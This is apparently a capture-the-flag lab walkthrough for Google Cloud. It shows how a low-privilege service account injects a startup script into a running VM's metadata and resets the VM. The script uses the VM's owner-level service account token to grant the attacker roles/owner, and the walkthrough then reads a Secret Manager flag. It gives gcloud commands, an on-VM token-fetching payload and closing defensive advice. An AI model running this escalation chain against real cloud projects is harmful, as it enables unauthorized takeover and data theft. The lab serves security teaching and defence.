# Solution: Compute Engine Running VM Metadata Inject + Reset with actAs to Admin

A running Compute Engine VM is only as trustworthy as the service account attached to it. Anyone who can edit that VM's metadata and reboot it can run arbitrary code as the attached identity -- startup scripts execute as root on boot, and from inside the VM they can mint the attached service account's OAuth2 token straight from the GCE metadata endpoint. When the attached service account is more privileged than the people who can edit the instance, that gap is a privilege escalation path.

This lab models the "existing-actas" variant of that pattern. A VM named `pl-cmp002-target-vm` is already running with a `roles/owner` service account attached. You start as a low-privilege service account that holds nothing on the project directly -- but it does hold `iam.serviceAccounts.actAs` on the VM's attached SA, plus `compute.instances.setMetadata` and `compute.instances.reset`. That is enough. You never create a VM; you hijack the one that already exists.

The clever part is that you never see the attached service account's token. Instead of exfiltrating credentials to an attacker endpoint, your injected startup script performs the privileged action -- a `setIamPolicy` call that grants your own service account `roles/owner` -- entirely on the VM. The token never leaves the instance, so the attack is fully self-contained and needs no callback infrastructure.

## The Challenge

You control the `pl-prod-cmp002-start` service account. On its own it is nearly powerless: it has no project-level roles that let it read secrets or touch IAM. What it does have, delivered through two tightly scoped custom roles, is:

- `iam.serviceAccounts.actAs` on `pl-prod-cmp002-target` (SA-scoped -- it does not appear in the project IAM policy)
- `compute.instances.setMetadata` and `compute.instances.reset` at the project level

The target VM `pl-cmp002-target-vm` is an `e2-micro` Debian 12 instance that Terraform created and left running, with `pl-prod-cmp002-target` attached at `cloud-platform` scope. That target service account holds `roles/owner` on the project. Your goal is to turn metadata-write-plus-reboot on that VM into `roles/owner` for yourself, and then read the CTF flag stored in Secret Manager.

The lab grants your ADC identity `roles/iam.serviceAccountTokenCreator` on the starting service account, so throughout this walkthrough you act as `pl-prod-cmp002-start` with `--impersonate-service-account` -- no static keys anywhere.

## Reconnaissance

First, confirm who you are and that you are, in fact, powerless to begin with:

```bash
# Confirm you can act as the starting SA
gcloud auth print-access-token \
    --impersonate-service-account=pl-prod-cmp002-start@PROJECT_ID.iam.gserviceaccount.com

# Confirm the starting SA cannot read the flag yet
gcloud secrets versions access latest --secret=pl-gcp-compute-002-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cmp002-start@PROJECT_ID.iam.gserviceaccount.com
# Expected: PERMISSION_DENIED
```

Now map the terrain. List the service accounts and the running instances, and look for a VM whose attached service account you can act as:

```bash
gcloud iam service-accounts list --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cmp002-start@PROJECT_ID.iam.gserviceaccount.com

gcloud compute instances list --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cmp002-start@PROJECT_ID.iam.gserviceaccount.com
```

The SA-scoped `actAs` grant will not show up in the project IAM policy, so check the target service account's own policy to confirm you hold it, and confirm the target is `roles/owner`:

```bash
gcloud iam service-accounts get-iam-policy \
    pl-prod-cmp002-target@PROJECT_ID.iam.gserviceaccount.com \
    --impersonate-service-account=pl-prod-cmp002-start@PROJECT_ID.iam.gserviceaccount.com

gcloud projects get-iam-policy PROJECT_ID --format=json \
    | jq '.bindings[] | select(.role == "roles/owner")'
```

You now know the shape of the path: `pl-cmp002-target-vm` runs as a `roles/owner` service account, you can edit that VM's metadata and reset it, and you can act as its attached SA. That is remote code execution as an owner.

## Exploitation

The attack has three moving parts: build a startup script that performs the privileged action on the VM, inject it into the running VM's metadata, and reboot the VM so it runs.

**Build the on-VM payload.** The startup script runs as root on boot. It reads the attached service account's token from the GCE metadata endpoint (reachable only from inside the VM), reads the current project IAM policy, adds your starting service account to `roles/owner` while preserving every existing binding, and writes it back with `setIamPolicy`. Conceptually:

```bash
# Runs as root on the VM at boot
TOKEN=$(curl -s -H "Metadata-Flavor: Google" \
    "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
    | python3 -c "import sys,json;print(json.load(sys.stdin)['access_token'])")

# Read the current policy as the attached (owner) SA, append starting_sa to roles/owner,
# then POST it back to projects:setIamPolicy -- all with $TOKEN, which never leaves the VM.
```

The key insight: the privileged call happens here, inside the instance, using a token the attacker never touches. There is no exfiltration step and no attacker-controlled endpoint.

**Inject the script into the running VM.** `setMetadata` uses optimistic concurrency -- it requires the instance's current metadata fingerprint, and at the raw-API level it replaces all metadata, so you read the existing metadata first and merge your `startup-script` key in. `gcloud compute instances add-metadata` handles the fingerprint and the merge for you:

```bash
# Read the fingerprint (compute.instances.get -- substitutable recon)
gcloud compute instances describe pl-cmp002-target-vm \
    --zone=REGION-a --project=PROJECT_ID \
    --format='value(metadata.fingerprint)' \
    --impersonate-service-account=pl-prod-cmp002-start@PROJECT_ID.iam.gserviceaccount.com

# Inject the startup script (actAs on the attached SA is enforced here, asynchronously)
gcloud compute instances add-metadata pl-cmp002-target-vm \
    --zone=REGION-a --project=PROJECT_ID \
    --metadata-from-file=startup-script=/path/to/startup.sh \
    --impersonate-service-account=pl-prod-cmp002-start@PROJECT_ID.iam.gserviceaccount.com
```

`actAs` on the attached service account is checked here, but asynchronously: the `setMetadata` write is accepted immediately and the zone operation fails later if you lack actAs. With the raw compute v1 API you would call `POST .../instances/pl-cmp002-target-vm/setMetadata` and then poll the returned zone operation to `DONE` to see the actAs result -- that is exactly what `./demo_attack.sh --api-only` does.

**Reboot so the script runs.** A startup script only executes on boot, so hard-reset the instance:

```bash
gcloud compute instances reset pl-cmp002-target-vm \
    --zone=REGION-a --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cmp002-start@PROJECT_ID.iam.gserviceaccount.com
```

As the VM comes back up, the startup script fires, mints the attached SA's token, and performs the `setIamPolicy` call that adds you to `roles/owner`.

## Verification

Give the VM time to boot and the on-VM `setIamPolicy` call to land (roughly 90-150 seconds), then confirm your starting service account is now an owner:

```bash
gcloud projects get-iam-policy PROJECT_ID --format=json \
    | jq '.bindings[] | select(.role == "roles/owner") | .members'
# Should now include: "serviceAccount:pl-prod-cmp002-start@PROJECT_ID.iam.gserviceaccount.com"
```

If it is not there yet, the VM may still be booting -- the startup script writes its progress to `/var/log/pl-cmp002-setiam.log` on the instance, which you can inspect over SSH if needed.

## Capture the Flag

With `roles/owner` on the project, the starting service account can read any Secret Manager secret -- `roles/owner` natively includes `secretmanager.versions.access`. Retrieve the flag using the starting service account's own newly elevated credentials:

```bash
gcloud secrets versions access latest \
    --secret=pl-gcp-compute-002-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cmp002-start@PROJECT_ID.iam.gserviceaccount.com
```

This works because the escalation happened against the project IAM policy itself: the on-VM script, acting as the owner service account, granted `pl-prod-cmp002-start` the `roles/owner` binding. You are no longer relying on the attached SA's token or any on-VM action -- your own impersonated credentials now carry owner-level access, which includes reading secrets. The same credentials that returned `PERMISSION_DENIED` during reconnaissance now read the flag directly.

## What Happened

You turned two unglamorous compute permissions plus an `actAs` grant into full project ownership. The vulnerability was never one permission on its own -- it was the combination: a running VM carrying a `roles/owner` service account, and a low-privilege identity allowed to rewrite that VM's startup metadata and reboot it. Metadata write plus reboot is code execution as whatever identity the VM runs as, and here that identity was an owner.

In real GCP environments this shows up wherever operational or automation service accounts accumulate `compute.instances.setMetadata`/`reset` alongside an `actAs` grant on a privileged VM's service account, often buried in custom roles that predefined-role-based tooling never flags. The defensive lesson is to treat the service account attached to a VM as a privilege ceiling for everyone who can edit or restart that VM, to keep workload service accounts far below `roles/owner`, and to alert on the tell-tale chain: a `startup-script` added to a privileged instance, an immediate `reset`, and a `SetIamPolicy` from that instance's attached service account adding a new owner.
